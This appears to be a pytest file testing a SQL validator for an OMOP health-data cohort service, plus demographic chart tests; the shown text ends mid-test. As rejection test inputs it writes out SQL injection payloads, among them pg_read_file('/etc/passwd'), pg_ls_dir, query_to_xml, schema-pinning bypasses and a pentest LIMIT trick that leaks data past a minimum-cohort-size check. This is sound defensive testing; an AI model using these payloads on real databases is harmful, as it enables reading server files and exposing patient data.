def test_validate_query_pins_unqualified_tables_to_omop(query: str, expected_fragment: str):
    """Unqualified references are rewritten to omop.<table> in the emitted SQL.

    Asserting on the *emitted* string is the point: the emitted query is what reaches the engine,
    so pinning the AST node is only a fix if the pin survives emission.
    """
    emitted = validate_query(query)

    assert expected_fragment in emitted


def test_validate_query_does_not_pin_cte_references():
    """A name bound by WITH is not a schema-qualifiable table — pinning it would break the query.

    The CTE is deliberately not named ``p``: ``omop.p`` is a substring of ``omop.person``, so the
    negative assertion would pass for the wrong reason.
    """
    emitted = validate_query("WITH cohort_rows AS (SELECT * FROM omop.person) SELECT * FROM cohort_rows")

    assert "FROM cohort_rows" in emitted
    assert "omop.cohort_rows" not in emitted


def test_validate_query_pins_unqualified_tables_inside_a_cte_body():
    """The CTE exemption covers the bound name only, not the tables the CTE selects from."""
    emitted = validate_query("WITH p AS (SELECT * FROM pg_class) SELECT * FROM p")

    assert "omop.pg_class" in emitted


def test_validate_query_pins_table_outside_nested_cte_scope():
    """An inner CTE cannot exempt an unqualified table in its enclosing query."""
    emitted = validate_query(
        "WITH wrapper AS (WITH audit_log AS (SELECT 1) SELECT * FROM audit_log) SELECT * FROM audit_log"
    )

    assert "SELECT * FROM audit_log" in emitted
    assert emitted.endswith("SELECT * FROM omop.audit_log")


def test_validate_query_allows_pg_prefixed_cte_names_in_their_scope():
    """A scope-aware CTE exemption safely permits ordinary PostgreSQL CTE names."""
    emitted = validate_query("WITH pg_class AS (SELECT 1 AS x) SELECT * FROM pg_class")

    assert emitted.endswith("SELECT * FROM pg_class")


@pytest.mark.parametrize(
    "query",
    [
        "SELECT * FROM pg_catalog.pg_ls_dir('/')",
        "SELECT * FROM public.some_func()",
        "SELECT * FROM otherdb.pg_catalog.pg_ls_dir('/')",
    ],
)
def test_validate_query_rejects_schema_qualified_table_functions(query: str):
    """A *qualified* table-valued function must not escape the schema check.

    sqlglot parses it as an exp.Table with an empty ``.name`` but a populated ``.db``, so a skip
    keyed on the name steps over the schema check — which is exactly the regression this test
    exists to prevent. The unqualified-function case below is the one that legitimately skips.
    """
    with pytest.raises(HTTPException, match="is not accessible|Cross-database"):
        validate_query(query)


@pytest.mark.parametrize(
    "query",
    [
        "SELECT * FROM omop.pg_ls_dir('/')",
        "SELECT * FROM omop.pg_read_file('/etc/passwd')",
    ],
)
def test_validate_query_rejects_omop_qualified_table_functions(query: str):
    """An *omop*-qualified table-valued function must still face the function allowlist.

    It passes the schema check by construction, and the tree-wide ``exp.Anonymous`` walk skips
    nodes an ``exp.Table`` owns — so this was the one spelling that reached the emit without
    touching either allowlist. Not exploitable while nothing is installed in ``omop``, but the
    control is an allowlist in every other position and must be one here too.
    """
    with pytest.raises(HTTPException, match="not an allowed table-valued function"):
        validate_query(query)


def test_validate_query_pins_across_lexical_cte_scopes():
    """A CTE bound in one scope must not exempt a physical table in another.

    Postgres CTE visibility is lexical: the outer ``person`` here is *not* the inner CTE, so it must
    still be pinned. A statement-wide alias set exempts it — and with ``public`` on the search path
    that is a read outside omop.
    """
    emitted = validate_query("SELECT * FROM person, (WITH person AS (SELECT 1 AS x) SELECT x FROM person) z")

    assert "omop.person" in emitted


def test_validate_query_leaves_table_valued_functions_alone():
    """``FROM generate_series(...)`` parses as an exp.Table with no name and no schema to pin."""
    emitted = validate_query("SELECT * FROM generate_series(1, 10)")

    assert "GENERATE_SERIES" in emitted.upper()
    assert "omop." not in emitted


@pytest.mark.parametrize(
    ("query", "catalog_table"),
    [
        ('WITH "PG_CLASS" AS (SELECT 1 AS x) SELECT relname FROM PG_CLASS', "pg_class"),
        ('WITH "PG_ROLES" AS (SELECT 1 AS x) SELECT rolname FROM PG_ROLES', "pg_roles"),
        ('WITH "PG_TABLES" AS (SELECT 1 AS x) SELECT tablename FROM PG_TABLES', "pg_tables"),
    ],
)
def test_validate_query_pins_when_a_quoted_cte_name_cannot_bind_the_reference(query: str, catalog_table: str):
    """A quoted CTE name must not exempt an unquoted reference to a real catalog table.

    ``scope.cte_sources`` is keyed on the CTE's literal text, so a raw string comparison matches
    ``"PG_CLASS"`` against ``PG_CLASS`` and exempts it. Postgres does not agree: the quoted CTE is
    ``PG_CLASS`` while the unquoted reference folds to ``pg_class``, which the CTE cannot bind — so
    it resolves through the implicit ``pg_catalog`` and the pin is bypassed entirely.
    """
    emitted = validate_query(query)

    assert f"{ALLOWED_SCHEMA}.{catalog_table}" in emitted.lower()


@pytest.mark.parametrize(
    ("query", "cte_name"),
    [
        ("WITH cohort AS (SELECT person_id FROM omop.person) SELECT COUNT(*) FROM COHORT", "cohort"),
        ("WITH COHORT AS (SELECT person_id FROM omop.person) SELECT COUNT(*) FROM cohort", "cohort"),
        ('WITH "Mixed" AS (SELECT 1 AS x) SELECT x FROM "Mixed"', "mixed"),
    ],
)
def test_validate_query_exempts_a_cte_the_reference_can_actually_bind(query: str, cte_name: str):
    """Case-differing references to an unquoted CTE bind to it in Postgres, so must stay unpinned.

    Pinning them rewrites a working query to ``omop.<name>``. For the most likely CTE name in this
    product that is not even a clean error: ``omop.cohort`` is a real, empty OMOP CDM table, so the
    researcher silently gets a count of zero.
    """
    emitted = validate_query(query)

    # Quotes are stripped so a pinned *quoted* reference (omop."Mixed") is caught too.
    assert f"{ALLOWED_SCHEMA}.{cte_name}" not in emitted.lower().replace('"', "")


@pytest.mark.parametrize(
    "query",
    [
        "SELECT * FROM pg_ls_dir('/')",
        "SELECT * FROM pg_read_file('/etc/passwd')",
        "SELECT * FROM query_to_xml('SELECT 1', true, false, '')",
        "SELECT * FROM pg_show_all_settings()",
    ],
)
def test_validate_query_rejects_unqualified_table_functions_outside_the_allowlist(query: str):
    """An unqualified table-valued function resolves through the implicit ``pg_catalog`` too.

    The schema pin only reaches ``exp.Table`` nodes carrying a name, so a set-returning function in
    the FROM clause skipped it entirely — including ``query_to_xml``, which executes a SQL string
    sqlglot never parses and so bypasses every other rule here as well.
    """
    with pytest.raises(HTTPException, match="not an allowed table-valued function"):
        validate_query(query)


@pytest.mark.parametrize(
    "query",
    [
        # LATERAL before a function FROM-item is a noise word in Postgres — this is the exact
        # call the FROM allowlist rejects — but sqlglot parses it as exp.Lateral, not exp.Table,
        # so the scope walk never sees it.
        "SELECT * FROM LATERAL pg_ls_dir('/')",
        "SELECT * FROM omop.person, LATERAL query_to_xml('SELECT person_id FROM omop.person', true, false, '') q",
        # Scalar position: pg_read_file returns text and query_to_xml executes its SQL argument,
        # so the select list is as dangerous as the FROM clause for both.
        "SELECT pg_read_file('/etc/passwd')",
        "SELECT query_to_xml('SELECT person_id FROM omop.person', true, false, '')",
        # A derived table hides the call one scope down.
        "SELECT * FROM (SELECT pg_ls_dir('/')) t",
        # Qualified calls parse as exp.Dot wrapping the same Anonymous node.
        "SELECT pg_catalog.pg_read_file('/etc/passwd')",
        # Postgres folds the unquoted name; the check must fold with it.
        "SELECT PG_READ_FILE('/etc/passwd')",
        # Any expression position will do — a predicate runs the function per row.
        "SELECT person_id FROM omop.person WHERE pg_read_file('/etc/passwd') IS NOT NULL",
        # An allowed function nested inside a disallowed one does not exempt the outer call.
        "SELECT person_id FROM omop.person WHERE pg_read_file(make_date(2000, 1, 1)::text) IS NOT NULL LIMIT 1",
    ],
)
def test_validate_query_rejects_unrecognised_functions_in_any_position(query: str):
    """A catalog function is callable anywhere an expression is, not only as a FROM item.

    The FROM-clause allowlist inspects ``scope.tables`` — ``exp.Table`` nodes only — so a
    ``LATERAL`` function item (``exp.Lateral``), a select-list call, or a call inside a predicate
    never reached it while Postgres still resolved all of them through the implicit ``pg_catalog``.
    Every such spelling parses as ``exp.Anonymous`` (sqlglot models the SQL-standard functions as
    typed nodes), so unrecognised functions are allowlisted tree-wide.
    """
    with pytest.raises(HTTPException, match="is not an allowed function"):
        validate_query(query)


def test_validate_query_allows_unrecognised_but_benign_scalar_functions():
    """Benign Postgres functions sqlglot does not model must keep working in cohort SQL.

    ``age`` is the canonical example — it is how a cohort query derives patient age — and it
    parses as ``exp.Anonymous`` exactly like ``pg_read_file`` does, so it must be on the
    unrecognised-function allowlist rather than collateral damage of it.
    """
    emitted = validate_query("SELECT age(CURRENT_DATE, p.birth_datetime) FROM person p")

    assert "age(" in emitted.lower()
    assert "omop.person" in emitted


@pytest.mark.parametrize(
    "query",
    [
        # Select list: a birth date built from OMOP's year/month/day columns.
        "SELECT make_date(year_of_birth, coalesce(month_of_birth, 1), coalesce(day_of_birth, 1)) FROM omop.person",
        # WHERE: the exact-age filter from FLIP#1908's acceptance criteria.
        "SELECT person_id FROM omop.person WHERE make_date(year_of_birth, coalesce(month_of_birth, 1), "
        "coalesce(day_of_birth, 1)) <= DATE '2008-01-01' LIMIT 100",
    ],
)
def test_validate_query_allows_make_date(query: str):
    """``make_date`` derives an exact birth date from OMOP's split date-of-birth columns.

    Like ``age`` it parses as ``exp.Anonymous``, so it must be on the unrecognised-function
    allowlist for exact-age cohort filters to work.
    """
    emitted = validate_query(query)

    assert "make_date(" in emitted.lower()
    assert "omop.person" in emitted


def test_validate_query_allows_lateral_over_an_allowed_table_function():
    """``LATERAL generate_series(...)`` is ordinary row-expansion SQL and must stay allowed."""
    emitted = validate_query("SELECT * FROM omop.person, LATERAL generate_series(1, 3) g")

    assert "generate_series(1, 3)" in emitted.lower()


@pytest.mark.parametrize(
    "query",
    [
        # The exact pentest payload — bypass of the cohort minimum-size protection.
        "SELECT * FROM testlarge LIMIT CASE WHEN (substr('abcd', 2, 1))='b' THEN 6 ELSE 1 END",
        # Same shape with an OMOP table.
        "SELECT * FROM omop.person LIMIT CASE WHEN 1=1 THEN 100 ELSE 1 END",
        # CASE in OFFSET.
        "SELECT * FROM omop.person OFFSET CASE WHEN 1=1 THEN 0 ELSE 5 END",
        # CASE inside a subquery's LIMIT.
        "SELECT * FROM (SELECT * FROM omop.person LIMIT CASE WHEN 1=1 THEN 1 ELSE 5 END) sub",
        # Non-literal LIMIT (subquery as count).
        "SELECT * FROM omop.person LIMIT (SELECT count(*) FROM omop.person)",
    ],
)
def test_validate_query_rejects_non_literal_limit_or_offset(query: str):
    """
    LIMIT / OFFSET must be literal integers so the row count cannot be a
    function of data values — that pattern was used in the legacy pentest
    to exfiltrate single character values one at a time via the cohort-size
    error message.
    """
    with pytest.raises(HTTPException, match="must be a literal integer"):
        validate_query(query)


# The node allowlist: the validator's whole vocabulary.


def test_every_allowed_node_is_a_sqlglot_class_in_the_right_set():
    """A name sqlglot does not have admits nothing; this fails when an upgrade renames one."""
    for name in _ALLOWED_FUNCTION_NODES:
        assert issubclass(getattr(exp, name), exp.Func), name
    for name in _ALLOWED_SYNTAX_NODES:
        assert issubclass(getattr(exp, name), exp.Expression), name
        assert not issubclass(getattr(exp, name), exp.Func), name


@pytest.mark.parametrize(
    "name",
    [
        "AnonymousAggFunc",
        "CombinedAggFunc",
        "ParameterizedAgg",
        "CombinedParameterizedAgg",
        "SHA2",
        "NextValueFor",
        "TryCast",
        "CurrentUser",
        "ByteString",
        "National",
        "HexString",
        "BitString",
        "RawString",
        "Placeholder",
        "Parameter",
        "Lock",
        "PivotAny",
        "Command",
        "Dot",
    ],
)
def test_the_nodes_that_print_or_read_more_than_they_show_are_not_allowed(name: str):
    assert hasattr(exp, name)
    assert name not in _ALLOWED_NODES


@pytest.mark.parametrize(
    "query",
    [
        "SELECT p.person_id, p.year_of_birth AS yob FROM omop.person p "
        "WHERE p.year_of_birth BETWEEN 1950 AND 2000 AND p.gender_concept_id IN (8507, 8532)",
        "SELECT DISTINCT person_id FROM omop.condition_occurrence WHERE condition_concept_id <> 0 "
        "AND condition_start_date >= '2020-01-01' "
        "AND NOT (condition_end_date IS NULL OR condition_end_date < CURRENT_DATE)",
        "SELECT person_id, COUNT(*) AS n, COUNT(DISTINCT visit_occurrence_id), SUM(quantity), AVG(value_as_number), "
        "MIN(x), MAX(x), STDDEV(x), VARIANCE(x) FROM omop.measurement GROUP BY person_id HAVING COUNT(*) > 1 "
        "ORDER BY n DESC NULLS LAST, person_id ASC LIMIT 100 OFFSET 10",
        "SELECT person_id, ROW_NUMBER() OVER (PARTITION BY person_id ORDER BY measurement_date DESC) AS rn, "
        "RANK() OVER w, DENSE_RANK() OVER w, LAG(value_as_number, 1) OVER w, LEAD(value_as_number) OVER w, "
        "FIRST_VALUE(x) OVER w, LAST_VALUE(x) OVER w, NTILE(4) OVER w, SUM(x) OVER (PARTITION BY person_id "
        "ORDER BY d ROWS BETWEEN UNBOUNDED PRECEDING AND CURRENT ROW) FROM omop.measurement "
        "WINDOW w AS (PARTITION BY person_id ORDER BY measurement_date)",
        "SELECT person_id, CASE WHEN year_of_birth < 1950 THEN 'old' WHEN year_of_birth < 1990 THEN 'mid' "
        "ELSE 'young' END AS band, COALESCE(gender_source_value, 'U'), NULLIF(race_source_value, ''), "
        "GREATEST(a, b), LEAST(a, b) FROM omop.person",
        "SELECT person_id, UPPER(a), LOWER(a), TRIM(a), LTRIM(a), RTRIM(a), LENGTH(a), SUBSTRING(a FROM 1 FOR 3), "
        "SUBSTR(a, 1, 3), LEFT(a, 2), RIGHT(a, 2), REPLACE(a, 'x', 'y'), CONCAT(a, b), a || b, POSITION('x' IN a), "
        "STRPOS(a, 'x'), SPLIT_PART(a, '-', 1), INITCAP(a), CONCAT_WS('-', a, b) FROM omop.person",
        "SELECT person_id FROM omop.person WHERE a LIKE 'x%' OR a ILIKE '%y' OR a NOT LIKE '_z' OR a SIMILAR TO 'q' "
        "OR a ~ '^r' OR a ~* 's' OR a IS DISTINCT FROM b OR a IS NOT DISTINCT FROM b OR a IS TRUE OR a IS NOT NULL "
        "OR a LIKE '100!%' ESCAPE '!'",
        "SELECT person_id, ABS(x), ROUND(x, 2), ROUND(x), CEIL(x), CEILING(x), FLOOR(x), TRUNC(x), MOD(x, 2), x % 2, "
        "POWER(x, 2), SQRT(x), EXP(x), LN(x), LOG(x), SIGN(x), x + 1, x - 1, x * 2, x / 2, -x FROM omop.measurement",
        "SELECT person_id, EXTRACT(YEAR FROM birth_datetime), DATE_PART('year', birth_datetime), "
        "DATE_TRUNC('month', birth_datetime), AGE(birth_datetime), AGE(CURRENT_DATE, birth_datetime), NOW(), "
        "CURRENT_DATE, CURRENT_TIMESTAMP, birth_datetime + INTERVAL '1 year', birth_datetime - INTERVAL '6 months', "
        "CURRENT_DATE - 30, MAKE_DATE(year_of_birth, month_of_birth, day_of_birth), "
        "TO_CHAR(birth_datetime, 'YYYY-MM'), "
        "TO_DATE('2020-01-01', 'YYYY-MM-DD'), CAST(x AS DATE), x::date, x::int, DATE '2020-01-01', "
        "TIMESTAMP '2020-01-01 00:00:00', birth_datetime AT TIME ZONE 'UTC' FROM omop.person",
        "SELECT p.person_id FROM omop.person p INNER JOIN omop.visit_occurrence v ON v.person_id = p.person_id "
        "LEFT JOIN omop.death d USING (person_id) RIGHT JOIN omop.location l ON l.location_id = p.location_id "
        "FULL OUTER JOIN omop.care_site c ON TRUE CROSS JOIN omop.provider pr NATURAL JOIN omop.observation_period",
        "SELECT person_id FROM omop.person "
        "WHERE EXISTS (SELECT 1 FROM omop.death d WHERE d.person_id = person.person_id) "
        "AND person_id IN (SELECT person_id FROM omop.visit_occurrence) AND year_of_birth > ALL (SELECT 1900) "
        "AND year_of_birth = ANY (SELECT year_of_birth FROM omop.person) AND person_id NOT IN (1, 2, 3)",
        "WITH a AS (SELECT person_id FROM omop.person), b AS (SELECT person_id FROM a) SELECT person_id FROM b "
        "UNION SELECT person_id FROM a UNION ALL SELECT person_id FROM omop.death "
        "INTERSECT SELECT person_id FROM omop.person EXCEPT SELECT 1",
        "WITH RECURSIVE anc AS (SELECT descendant_concept_id FROM omop.concept_ancestor WHERE ancestor_concept_id = 1 "
        "UNION ALL SELECT ca.descendant_concept_id FROM omop.concept_ancestor ca "
        "JOIN anc ON anc.descendant_concept_id = ca.ancestor_concept_id) "
        "SELECT descendant_concept_id AS person_id FROM anc",
        "SELECT s.person_id FROM (SELECT person_id FROM omop.person) AS s, LATERAL (SELECT 1 AS one) l",
        "SELECT person_id, STRING_AGG(a, ',' ORDER BY a), ARRAY_AGG(a), BOOL_AND(b), BOOL_OR(b), "
        "COUNT(*) FILTER (WHERE a IS NOT NULL), PERCENTILE_CONT(0.5) WITHIN GROUP (ORDER BY x) "
        "FROM omop.person GROUP BY 1",
        "SELECT person_id FROM omop.person ORDER BY 1 FETCH FIRST 10 ROWS ONLY",
        "SELECT g AS person_id FROM generate_series(1, 10) AS g",
        "SELECT u AS person_id FROM unnest(ARRAY[1, 2, 3]) AS u",
        "SELECT v.a AS person_id FROM (VALUES (1), (2)) AS v(a)",
        "SELECT person_id FROM omop.person WHERE (a, b) IN ((1, 2), (3, 4)) AND x = ANY(ARRAY[1, 2]) "
        "AND a::text = 'x' AND b IS NOT TRUE AND c = TRUE AND d != FALSE",
        "SELECT person_id, CAST(year_of_birth AS VARCHAR(10)), CAST(x AS NUMERIC(10, 2)), x::double precision, "
        "1.5e3, 'it''s', 'a;b', 'back\\slash', '100%', NULL, TRUE, -1 FROM omop.person",
        "SELECT person_id FROM omop.person GROUP BY ROLLUP(person_id), CUBE(a), GROUPING SETS ((a), (b))",
        "SELECT DISTINCT ON (person_id) person_id, a FROM omop.person ORDER BY person_id, a",
        "SELECT person_id FROM omop.person TABLESAMPLE SYSTEM (10) REPEATABLE (42)",
        "SELECT p.* FROM omop.person p WHERE a NOT BETWEEN 1 AND 2 AND b IN ('x') AND NOT EXISTS (SELECT 1)",
    ],
)
def test_validate_query_accepts_ordinary_cohort_sql(query: str):
    """The allowlist is wide enough for the SQL a cohort is written in; this is what pins it open."""
    assert validate_query(query)


# The gate on the emitted text.


def test_the_emitted_text_must_be_a_single_statement():
    """A generator that printed a second statement would be caught whatever the tree said."""
    tree = sqlglot.parse_one("SELECT person_id FROM omop.person", read="postgres")

    with pytest.raises(HTTPException, match="Could not validate query|Exactly one"):
        _check_emitted(tree, "SELECT person_id FROM omop.person; SELECT pg_sleep(1)", get_backend())


@pytest.mark.parametrize(
    "emitted",
    [
        "SELECT person_id FROM omop.person WHERE 1 = 1",
        "SELECT person_id, PG_SLEEP(1) FROM omop.person",
        "SELECT person_id FROM omop.person, pg_roles",
        "SELECT person_id FROM omop.person FOR UPDATE",
        "SELECT person_id FROM omop.persons",
        "SELECT person_id FROM",
    ],
    ids=["extra-predicate", "extra-function", "extra-table", "extra-clause", "other-table", "unparseable"],
)
def test_the_emitted_text_must_read_back_as_the_validated_tree(emitted):
    """On PostgreSQL the re-parsed text has to equal the tree every rule was applied to."""
    tree = sqlglot.parse_one("SELECT person_id FROM omop.person", read="postgres")

    with pytest.raises(HTTPException) as exc_info:
        _check_emitted(tree, emitted, get_backend())
    assert exc_info.value.status_code == 400


def test_the_emitted_text_is_accepted_when_it_reads_back_as_the_tree():
    tree = sqlglot.parse_one("SELECT person_id FROM omop.person", read="postgres")

    _check_emitted(tree, "SELECT person_id FROM omop.person", get_backend())


def test_validate_query_refuses_what_the_generator_drops():
    """PIVOT is not PostgreSQL: the generator leaves it out, and the read-back notices."""
    with pytest.raises(HTTPException, match="Could not validate query"):
        validate_query("SELECT * FROM omop.person PIVOT (MAX(year_of_birth) FOR gender_source_value IN ('M', 'F'))")


def test_a_translated_emit_is_checked_by_its_tokens():
    """Where the emit is a translation, a string that left its quotes changes the token stream."""
    tree = sqlglot.parse_one("SELECT person_id FROM omop.person WHERE person_source_value = 'a'", read="postgres")
    backend = make_snowflake()
    _check_emitted(tree, "SELECT person_id FROM omop.person WHERE person_source_value = 'a'", backend)
    with pytest.raises(HTTPException, match="Could not validate query"):
        _check_emitted(
            tree,
            "SELECT person_id FROM omop.person WHERE person_source_value = 'a' OR 1 = (SELECT 1) OR '' = ''",
            backend,
        )


# Type allowlist: every type a query names is an ordinary scalar.


@pytest.mark.parametrize(
    "target",
    [
        "regclass",
        "regtype",
        "regproc",
        "regprocedure",
        "regoper",
        "regoperator",
        "regnamespace",
        "regrole",
        "regconfig",
        "regdictionary",
        "regcollation",
        "oid",
        '"regclass"',
        "pg_catalog.regclass",
        "xml",
        "json",
        "jsonb",
        "name",
        "bytea",
        "int[]",
        "some_udt",
    ],
)
@pytest.mark.parametrize(
    "template",
    [
        "SELECT person_id, CAST(person_source_value AS {target}) AS v FROM omop.person",
        "SELECT person_id, person_source_value::{target} AS v FROM omop.person",
        "SELECT person_id FROM omop.person WHERE CAST(CAST(person_source_value AS text) AS {target}) IS NOT NULL",
        "SELECT person_id, (SELECT CAST(c.concept_name AS {target}) FROM omop.concept c LIMIT 1) FROM omop.person",
    ],
    ids=["cast", "double-colon", "nested-in-where", "subquery"],
)
def test_validate_query_rejects_types_outside_the_allowlist(template: str, target: str):
    """A cast to an object-identifier, JSON, XML, array, binary or unknown type is refused wherever it sits."""
    with pytest.raises(HTTPException) as exc_info:
        validate_query(template.format(target=target))
    assert exc_info.value.status_code == 400
    assert "is not an allowed type" in exc_info.value.detail


@pytest.mark.parametrize(
    "query",
    [
        "SELECT regclass 'person' FROM omop.person",
        "SELECT TRY_CAST(person_source_value AS regclass) FROM omop.person",
        "SELECT u.a FROM omop.person, unnest(ARRAY[person_source_value]) AS u(a regclass)",
    ],
    ids=["typed-literal", "try-cast", "alias-column-definition"],
)
def test_validate_query_rejects_a_disallowed_type_outside_a_plain_cast(query: str):
    """The rule follows the type, not the CAST keyword: other positions convert as a cast does."""
    with pytest.raises(HTTPException) as exc_info:
        validate_query(query)
    assert exc_info.value.status_code == 400
    assert exc_info.value.detail == "'regclass' is not an allowed type."


@pytest.mark.parametrize(
    "target",
    [
        "int",
        "integer",
        "smallint",
        "bigint",
        "numeric",
        "numeric(10, 2)",
        "decimal",
        "real",
        "float",
        "double precision",
        "char(3)",
        "varchar",
        "varchar(20)",
        "text",
        "date",
        "time",
        "timestamp",
        "timestamp without time zone",
        "timestamp with time zone",
        "timestamptz",
        "interval",
        "boolean",
        "uuid",
    ],
)
def test_validate_query_accepts_ordinary_scalar_types(target: str):
    """The conversions a cohort query uses still pass, in both spellings."""
    assert "omop.person" in validate_query(f"SELECT CAST(year_of_birth AS {target}) AS v FROM omop.person")
    assert "omop.person" in validate_query(f"SELECT year_of_birth::{target} AS v FROM omop.person")


def test_validate_query_accepts_typed_literals_and_intervals():
    """``DATE '...'`` parses as a cast to DATE, and an interval literal is not a cast at all."""
    query = (
        "SELECT person_id FROM omop.person "
        "WHERE birth_datetime < DATE '2000-01-01' AND birth_datetime > CURRENT_DATE - INTERVAL '90 years'"
    )
    assert "omop.person" in validate_query(query)


# Every cohort query the repo ships: the tutorials' and flip-api's example. Absent when only the
# service directory is present (the image the Docker test target runs in), where the set is empty
# and pytest skips the case.
_REPO_ROOT = Path(__file__).resolve().parents[4]
_SHIPPED_QUERIES = sorted(
    [
        *_REPO_ROOT.glob("fl-tutorials/**/query*.sql"),
        *_REPO_ROOT.glob("fl-apps/**/query*.sql"),
        *_REPO_ROOT.glob("flip-api/tests/example_query.sql"),
    ]
)


@pytest.mark.parametrize("path", _SHIPPED_QUERIES, ids=lambda path: str(path.relative_to(_REPO_ROOT)))
def test_validate_query_accepts_every_shipped_cohort_query(path: Path):
    """The type allowlist does not refuse a cohort query the repo itself ships."""
    assert validate_query(path.read_text(encoding="utf-8"))


# Tests for get_sex_distribution / get_age_distribution without person_id


@pytest.mark.parametrize(
    ("func", "name"),
    [
        pytest.param(get_sex_distribution, "Sex Distribution", id="sex"),
        pytest.param(get_age_distribution, "Age Distribution", id="age"),
    ],
)
def test_demographic_chart_is_empty_without_person_id(func, name):
    """A DataFrame without a person_id column yields an empty chart."""
    df = pd.DataFrame({"accession_id": ["id_1", "id_2"], "modality": ["CT", "MR"]})

    assert func(df) == {"name": name, "results": []}


# Tests for get_sex_distribution


@patch("data_access_api.services.cohort.get_records")
def test_get_sex_distribution_with_person_id(mock_get_records):
    """
    Test get_sex_distribution when DataFrame has person_id column.
    """
    # Mock the input DataFrame with person_id
    df = pd.DataFrame(
        {
            "person_id": [1, 2, 3, 1, 2],  # Some duplicates
            "accession_id": ["id_1", "id_2", "id_3", "id_4", "id_5"],
        }
    )

    # Mock the response from get_records (sex distribution query result)
    mock_sex_data = pd.DataFrame(
        {
            "sex": ["M", "F"],
            "count": [2, 1],
        }
    )
    mock_get_records.return_value = mock_sex_data

    result = get_sex_distribution(df)

    expected = {
        "name": "Sex Distribution",
        "results": [
            {"value": "M", "count": 2},
            {"value": "F", "count": 1},
        ],
    }

    assert result == expected
    # Verify the SQL query was called with a parameterized IN clause and the correct unique person IDs
    mock_get_records.assert_called_once()
    call_kwargs = mock_get_records.call_args[1]
    query_sql = str(call_kwargs["query"])
    assert "person_ids" in query_sql
    assert "omop.person" in query_sql
    assert call_kwargs["params"] == {"person_ids": [1, 2, 3]}
    # Ensure raw interpolation of IDs into the SQL text is not used
    assert "1, 2, 3" not in query_sql


def test_get_sex_distribution_reads_the_gender_concept_before_the_source_value():
    """The standard concept decides (the Synthea EHR rows carry no source value); the source value covers the rest."""
    engine = create_engine("sqlite://")
    with engine.begin() as connection:
        connection.exec_driver_sql("ATTACH DATABASE ':memory:' AS omop")
        connection.exec_driver_sql(
            "CREATE TABLE omop.person (person_id INTEGER, gender_concept_id INTEGER, gender_source_value TEXT)"
        )
        connection.exec_driver_sql(
            "INSERT INTO omop.person VALUES (1, 442985, 'M'), (2, 8507, NULL), (3, 8532, ''), (4, 8532, 'M'), "
            "(5, 0, NULL), (6, 0, 'O')"
        )

        def run(query, params):
            return pd.read_sql(query, connection, params=params)

        with patch("data_access_api.services.cohort.get_records", side_effect=run):
            result = get_sex_distribution(pd.DataFrame({"person_id": [1, 2, 3, 4, 5, 6]}))

    counts = {row["value"]: row["count"] for row in result["results"] if not pd.isna(row["value"])}
    # "O" has no Gender concept (0), so its source value carries it; only person 5, with neither, is unknown.
    assert counts == {"M": 2, "F": 2, "O": 1}
    assert sum(row["count"] for row in result["results"]) == 6


# Tests for get_age_distribution


@patch("data_access_api.services.cohort.get_records")
def test_get_age_distribution_with_person_id(mock_get_records):
    """
    Test get_age_distribution when DataFrame has person_id column.
    """
    # Mock the input DataFrame with person_id
    df = pd.DataFrame(
        {
            "person_id": [1, 2, 3],
            "accession_id": ["id_1", "id_2", "id_3"],
        }
    )

    # Mock the response from get_records (age distribution query result)
    mock_age_data = pd.DataFrame(
        {
            "age_group": [20.0, 30.0, 60.0],
            "count": [5, 3, 2],
        }
    )
    mock_get_records.return_value = mock_age_data

    result = get_age_distribution(df)

    expected = {
        "name": "Age Distribution",
        "results": [
            {"value": "20-29", "count": 5},
            {"value": "30-39", "count": 3},
            {"value": "60-69", "count": 2},
        ],
    }

    assert result == expected
    # Verify the SQL query was called with a parameterized IN clause and the correct unique person IDs
    mock_get_records.assert_called_once()
    call_kwargs = mock_get_records.call_args[1]
    query_sql = str(call_kwargs["query"])
    assert "person_ids" in query_sql
    assert "omop.person" in query_sql
    assert "year_of_birth" in query_sql
    # Optional in the CDM: a trust without the column must still get its chart.
    assert "birth_datetime" not in query_sql
    assert call_kwargs["params"] == {"person_ids": [1, 2, 3]}
    # Ensure raw interpolation of IDs into the SQL text is not used
    assert "1, 2, 3" not in query_sql


@patch("data_access_api.services.cohort.get_records")
def test_get_age_distribution_counts_a_person_with_no_birth_year_as_not_recorded(mock_get_records):
    """A NULL group is a bucket of its own, so the chart still adds up to the cohort."""
    mock_get_records.return_value = pd.DataFrame({"age_group": [30.0, None], "count": [12, 11]})

    result = get_age_distribution(pd.DataFrame({"person_id": range(23)}))

    assert result["results"] == [{"value": "30-39", "count": 12}, {"value": "Not recorded", "count": 11}]


@pytest.mark.parametrize(
    ("column", "failed"),
    [("year_of_birth", "Age Distribution"), ("gender_source_value", "Sex Distribution")],
)
@patch("data_access_api.services.cohort.get_records")
def test_get_statistics_survives_a_failed_person_lookup(mock_get_records, column, failed):
    """A person table without the column loses that chart, not the whole response."""

    def lookups(query=None, params=None, **kwargs):
        text = str(query)
        if column in text:
            raise RuntimeError("column does not exist")
        if "year_of_birth" in text:
            return pd.DataFrame({"age_group": [30.0], "count": [30]})
        if "gender_source_value" in text:
            return pd.DataFrame({"sex": ["F"], "count": [30]})
        return pd.DataFrame()

    mock_get_records.side_effect = lookups
    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="1",
        query_name="failed_lookup",
        query="SELECT person_id FROM omop.person",
        trust_id="mock_trust",
    )

    result = get_statistics(pd.DataFrame({"person_id": range(30)}), query_input, threshold=10)

    assert result.record_count == 30
    series = {item["name"]: item["results"] for item in result.data}
    assert series[failed] == []
    assert series[({"Age Distribution", "Sex Distribution"} - {failed}).pop()] != []


# Tests for make_other_category


def test_make_other_category_no_grouping_needed():
    """
    Test make_other_category when all items meet the minimum count threshold.
    """
    results = [
        {"value": "A", "count": 10},
        {"value": "B", "count": 8},
        {"value": "C", "count": 5},
    ]

    result = make_other_category(results, min_count=5)

    expected = [
        {"value": "A", "count": 10},
        {"value": "B", "count": 8},
        {"value": "C", "count": 5},
    ]

    assert result == expected


def test_make_other_category_with_grouping():
    """
    Test make_other_category when some items need to be grouped into 'Other'.
    """
    results = [
        {"value": "A", "count": 10},
        {"value": "B", "count": 8},
        {"value": "C", "count": 3},  # Below threshold
        {"value": "D", "count": 2},  # Below threshold
        {"value": "E", "count": 1},  # Below threshold
    ]

    result = make_other_category(results, min_count=5)

    expected = [
        {"value": "A", "count": 10},
        {"value": "B", "count": 8},
        {"value": OTHER_LABEL, "count": 6},  # 3 + 2 + 1
    ]

    assert result == expected


def test_make_other_category_all_below_threshold():
    """
    Test make_other_category when all items are below the threshold.
    """
    results = [
        {"value": "A", "count": 3},
        {"value": "B", "count": 2},
        {"value": "C", "count": 1},
    ]

